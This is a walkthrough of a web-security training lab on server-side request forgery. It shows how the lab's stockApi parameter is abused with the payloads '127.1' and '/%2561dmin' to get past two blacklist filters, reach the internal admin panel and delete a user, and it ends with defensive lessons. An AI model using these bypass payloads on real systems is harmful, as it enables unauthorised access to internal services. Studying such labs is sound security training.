## 📌 Lab Overview

This lab contains a stock check feature that fetches data from an internal system.

The developer has implemented **two weak anti-SSRF defenses** that need to be bypassed.

### Goal

Access the internal admin interface:

```text
http://localhost/admin
```

and delete the user:

```text
carlos
```

---

# 🎯 Vulnerability

**Server-Side Request Forgery (SSRF)**

**Type:**

```text
SSRF with blacklist-based input filter
```

The application accepts a user-controlled URL through:

```text
stockApi
```

The vulnerable endpoint is:

```http
POST /product/stock HTTP/2
```

---

# 🔍 Initial Request

The stock check request contained:

```http
POST /product/stock HTTP/2
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Referer: https://YOUR-LAB-ID.web-security-academy.net/product?productId=1

stockApi=http%3A%2F%2Fstock.weliketoshop.net%3A8080%2Fproduct%2Fstock%2Fcheck%3FproductId%3D1%26storeId%3D1
```

After decoding, the `stockApi` value is:

```text
http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1
```

The server uses this URL to fetch stock information.

This makes `stockApi` an SSRF injection point.

---

# 🧩 Investigating the JavaScript

I inspected:

```text
/resources/js/stockCheckPayload.js
```

The response contained:

```js
window.contentType = 'application/x-www-form-urlencoded';

function payload(data) {
    return new URLSearchParams(data).toString();
}
```

This tells us that the stock check form is serialized using:

```text
application/x-www-form-urlencoded
```

Therefore, URL encoding seen in the HTTP request is expected behavior.

---

## `stockCheck.js`

I also inspected:

```text
/resources/js/stockCheck.js
```

The relevant logic was:

```js
fetch(
    path,
    {
        method,
        headers: { 'Content-Type': window.contentType },
        body: payload(data)
    }
)
```

The JavaScript itself does **not** contain the anti-SSRF protection.

The important validation happens server-side.

---

# 🚫 Testing the First Defense

I first attempted to directly access the internal admin interface:

```text
stockApi=http://localhost/admin
```

The server responded:

```http
HTTP/2 400 Bad Request

"External stock check blocked for security reasons"
```

This confirms that an anti-SSRF filter is blocking the request.

---

# ❌ Encoding Attempt

I also experimented with URL encoding/double encoding.

Some attempts resulted in:

```text
"Missing parameter"
```

This showed that blindly encoding the entire URL can break the application's parameter parsing.

The important lesson is:

> Don't double-encode the entire `stockApi` value. The bypass requires encoding specific parts of the URL.

---

# 🔓 Bypass #1 — Alternative Representation of 127.0.0.1

The first defense blocks the obvious loopback address:

```text
127.0.0.1
```

However, the same address can be represented using the shortened IPv4 form:

```text
127.1
```

Therefore, instead of:

```text
http://127.0.0.1/admin
```

we use:

```text
http://127.1/admin
```

### Why?

`127.1` resolves to the loopback interface in the context used by the lab.

This can bypass a blacklist that specifically checks for:

```text
127.0.0.1
```

rather than properly validating the destination IP.

---

# 🚫 Reaching the Second Defense

After bypassing the first restriction, the request using:

```text
http://127.1/admin
```

encounters another restriction.

The application blocks the `admin` path.

This demonstrates the second weak anti-SSRF defense.

The attack flow is now:

```text
127.0.0.1
    ↓
Blocked by Defense #1
    ↓
127.1
    ↓
Defense #1 bypassed
    ↓
/admin
    ↓
Blocked by Defense #2
```

---

# 🔓 Bypass #2 — Double URL Encoding

The second defense detects the string:

```text
admin
```

We can bypass this filter using double URL encoding.

The letter:

```text
a
```

can be represented as:

```text
%61
```

Double encoding it gives:

```text
%2561
```

Therefore:

```text
admin
```

can be transformed into:

```text
%2561dmin
```

The resulting URL is:

```text
http://127.1/%2561dmin
```

---

# 🧠 Why `%2561` Works

The transformation happens in stages:

### First stage

```text
%2561
```

is decoded to:

```text
%61
```

### Second stage

```text
%61
```

is decoded to:

```text
a
```

Therefore:

```text
%2561dmin
```

eventually becomes:

```text
admin
```

The important concept is that the security filter and the component making the request do not perform the same number of decoding operations.

---

# 💥 Complete SSRF Bypass

The final bypass URL is:

```text
http://127.1/%2561dmin
```

The attack chain becomes:

```text
http://localhost/admin
        ↓
Blocked
        ↓
http://127.1/admin
        ↓
Defense #1 bypassed
        ↓
Blocked because of "admin"
        ↓
http://127.1/%2561dmin
        ↓
Defense #2 bypassed
        ↓
/admin
```

The request returned:

```http
HTTP/2 200 OK
```

which confirmed successful access to the internal admin interface.

---

# 🔥 Deleting `carlos`

After accessing the admin interface, the response exposed the delete functionality.

The objective was to use the internal admin endpoint to delete:

```text
carlos
```

The important point is that the request is still being performed through the vulnerable SSRF functionality.

Conceptually:

```text
Attacker
   ↓
/product/stock
   ↓
stockApi
   ↓
127.1
   ↓
Internal admin interface
   ↓
Delete carlos
```

The deletion succeeded and the lab was solved.

---

# 🧪 Burp Suite Workflow

## Step 1 — Intercept the stock check

Capture:

```http
POST /product/stock HTTP/2
```

Locate:

```text
stockApi=
```

---

## Step 2 — Confirm the SSRF filter

Try:

```text
http://localhost/admin
```

Expected:

```text
400
External stock check blocked for security reasons
```

---

## Step 3 — Bypass the IP restriction

Change:

```text
http://localhost/admin
```

to:

```text
http://127.1/admin
```

This bypasses the first weak defense.

---

## Step 4 — Bypass the path restriction

Change:

```text
/admin
```

to:

```text
/%2561dmin
```

Final URL:

```text
http://127.1/%2561dmin
```

---

## Step 5 — Verify access

A successful response:

```text
HTTP/2 200 OK
```

indicates that the internal admin interface has been reached.

---

## Step 6 — Perform the intended lab action

Use the exposed admin functionality to delete:

```text
carlos
```

The lab should then be marked as solved.

---

# 🔬 Attack Chain

```text
                    SSRF
                     │
                     ▼
             stockApi parameter
                     │
                     ▼
          Anti-SSRF Defense #1
                     │
              ┌──────┴──────┐
              │             │
        127.0.0.1          127.1
          blocked          allowed
                            │
                            ▼
                    /admin detected
                            │
                            ▼
                  Defense #2 blocks
                            │
                            ▼
                   /%2561dmin
                            │
                            ▼
                    Double decoding
                            │
                            ▼
                         /admin
                            │
                            ▼
                    Admin interface
                            │
                            ▼
                    Delete "carlos"
```

---

# 🧠 Important Lessons

## 1. Blacklists are fragile

Blocking known SSRF targets such as:

```text
localhost
127.0.0.1
```

is not sufficient.

An IP address can have multiple valid representations.

Example:

```text
127.0.0.1
127.1
```

A robust SSRF defense should validate the **resolved destination**, not simply search for suspicious strings.

---

## 2. URL parsing matters

Different components may parse and normalize URLs differently.

This can create security bypasses when:

```text
Validator
    ↓
Parser A
```

interprets the URL differently from:

```text
HTTP Client
    ↓
Parser B
```

---

## 3. Double encoding can bypass weak filters

A filter may search for:

```text
admin
```

but fail to recognize:

```text
%2561dmin
```

if decoding happens later in the request-processing chain.

The general concept is:

```text
Input
 ↓
Filter
 ↓
Decode
 ↓
Parser
 ↓
Request
```

If the filter operates before all normalization/decoding takes place, bypasses may be possible.

---

## 4. Don't encode the entire URL blindly

The failed experiments resulting in:

```text
Missing parameter
```

are a useful lesson.

There is a difference between:

```text
Encoding the parameter for HTTP transmission
```

and:

```text
Encoding characters inside the URL to bypass validation
```

You need to understand **which layer performs each decoding step**.

---

# 📝 Lab Summary

|Item|Value|
|---|---|
|Lab|SSRF with blacklist-based input filter|
|Vulnerability|SSRF|
|Injection point|`stockApi`|
|Original target|`stock.weliketoshop.net:8080`|
|Desired target|`localhost/admin`|
|Defense #1|Blocks direct loopback representation|
|Bypass #1|`127.1`|
|Defense #2|Blocks `admin`|
|Bypass #2|`%2561dmin`|
|Final URL|`http://127.1/%2561dmin`|
|Impact|Access internal admin interface|
|Final action|Delete `carlos`|

---

# 🔑 Key Takeaway

The most important lesson from this lab is:

```text
SSRF blacklist
      ↓
Don't only test obvious localhost
      ↓
Test alternate IP representations
      ↓
Analyze URL decoding/parsing
      ↓
Look for normalization discrepancies
      ↓
Bypass individual filters
      ↓
Reach internal functionality
```

> **A blacklist is not the same thing as proper SSRF validation.**